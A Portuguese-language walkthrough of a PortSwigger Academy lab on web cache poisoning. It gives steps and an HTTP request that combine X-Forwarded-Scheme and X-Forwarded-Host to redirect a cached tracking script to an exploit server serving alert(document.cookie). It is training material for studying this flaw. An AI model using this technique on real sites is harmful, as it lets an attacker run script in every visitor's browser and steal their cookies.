# Lab 03 — Web Cache Poisoning with Multiple Headers

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-with-multiple-headers  
**Categoria:** Web Cache Poisoning

## Objetivo
Executar `alert(document.cookie)` combinando múltiplos headers não-keyed.

## Vulnerabilidade
Um único header não é suficiente para o ataque. É necessário combinar `X-Forwarded-Scheme` e `X-Forwarded-Host`: o primeiro indica protocolo não-HTTPS (forçando um redirecionamento 302) e o segundo define o destino do redirecionamento. Juntos, redirecionam o carregamento do script de rastreamento para o servidor do atacante.

## Passos para resolver
1. Localize a requisição para `/resources/js/tracking.js` no histórico do Proxy
2. Envie para o Repeater com cache-buster
3. Teste `X-Forwarded-Scheme: nothttps` isoladamente — observe que gera redirecionamento 302
4. Adicione também `X-Forwarded-Host: example.com` — observe que o redirecionamento aponta para o host especificado
5. No exploit server, crie `/resources/js/tracking.js` contendo `alert(document.cookie)`
6. Configure os dois headers apontando para o exploit server
7. Reenvie até `X-Cache: hit`
8. Remova cache-buster e continue reenviando para manter o envenenamento

## Payload
```http
GET /resources/js/tracking.js HTTP/1.1
Host: LAB-ID.web-security-academy.net
X-Forwarded-Host: EXPLOIT-SERVER-ID.exploit-server.net
X-Forwarded-Scheme: nothttps

```

## Por que funciona
O servidor verifica `X-Forwarded-Scheme` para decidir se deve redirecionar para HTTPS. Ao fornecer um valor diferente de `https`, o servidor emite um 302 apontando para o host definido em `X-Forwarded-Host`. O cache armazena esse redirecionamento. Quando a vítima carrega a página, o navegador segue o redirect e busca o arquivo JavaScript do exploit server, executando `alert(document.cookie)`.
